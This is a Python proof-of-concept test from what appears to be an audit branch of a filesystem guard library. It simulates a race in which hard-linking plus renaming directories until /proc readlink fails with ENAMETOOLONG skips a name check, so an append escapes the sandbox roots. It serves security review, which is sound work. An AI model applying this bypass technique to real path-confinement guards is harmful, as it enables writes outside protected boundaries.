"""Linux: deterministic proof that the name check of spec 8 is skipped when the parent's /proc
path cannot be read, though /proc is mounted (final 1.0 review, audit branch only).

The attacker's timing is simulated: the audit hook (between decision and action) adds an outside
name to the checked file, and a wrapped os.fstat removes the inside name right before the guard
reads the link count on the handle. The guard then sees what the real attack (spec 8, "Hard links
on POSIX") makes it see: the checked identity, a link count of 1, a removed opened name.

- control: the name check catches it (race-detected), the outside file is untouched;
- long parent: in the same instant an ancestor directory inside the root is renamed to a longer
  name, so the parent's resolved path exceeds PATH_MAX. readlink("/proc/self/fd/<parent>") fails
  with ENAMETOOLONG, the check is skipped as if /proc were missing, and the append lands in the
  file that now lives only outside the roots.
"""

import os
import shutil
import sys
import tempfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "python", "src"))

import fsguard  # noqa: E402

SHORT = "d" * 100
LONG = "e" * 250
LEVELS = 30
RENAMED = 12


def run(long_parent: bool) -> None:
    base = os.path.realpath(tempfile.mkdtemp(prefix="fsg-poc-"))
    root = os.path.join(base, "root")
    outside = os.path.join(base, "outside")
    os.makedirs(outside)
    parts = [f"{i:02d}{SHORT}" for i in range(LEVELS)]
    deep = os.path.join(root, "t", *parts)
    os.makedirs(deep)
    target = os.path.join(deep, "f.txt")
    with open(target, "w") as f:
        f.write("INSIDE")
    out_name = os.path.join(outside, "f.txt")
    print(f"--- {'long parent' if long_parent else 'control'}: len(N)={len(target)}", flush=True)

    g = fsguard.Guard()
    g.add_root(root, fsguard.READ_WRITE)
    real_fstat = os.fstat
    ino = os.stat(target).st_ino
    state = {"armed": False, "fired": False}

    def fstat(fd, *a, **k):
        st = real_fstat(fd, *a, **k)
        if state["armed"] and not state["fired"] and st.st_ino == ino:
            state["fired"] = True
            os.unlink(target)  # the inside name goes; the file keeps its outside name
            if long_parent:
                # Lengthen the parent's path by renaming ancestors inside the root (bottom-up, so
                # each rename uses the not yet renamed path above it).
                for i in range(RENAMED, 0, -1):
                    old = os.path.join(root, "t", *parts[:i])
                    os.rename(old, os.path.join(os.path.dirname(old), f"{i - 1:02d}{LONG}"))
            st = real_fstat(fd, *a, **k)
        return st

    def hook(event):
        if event.op == "append" and not state["armed"]:
            os.link(target, out_name)
            state["armed"] = True
        return None

    g.on_event(hook)
    os.fstat = fstat
    try:
        g.append(target, b"PWNED")
        print("append: ok", flush=True)
    except fsguard.FsGuardError as exc:
        print(f"append: {exc.code}: {exc}", flush=True)
    finally:
        os.fstat = real_fstat
        g.close()
    with open(out_name) as f:
        content = f.read()
    print(f"hook fired: {state['fired']}; outside file now: {content!r}"
          f" -> {'WRITTEN THROUGH' if content != 'INSIDE' else 'untouched'}", flush=True)
    shutil.rmtree(base, ignore_errors=True)


def main() -> int:
    if not sys.platform.startswith("linux"):
        print("Linux only")
        return 0
    run(long_parent=False)
    run(long_parent=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
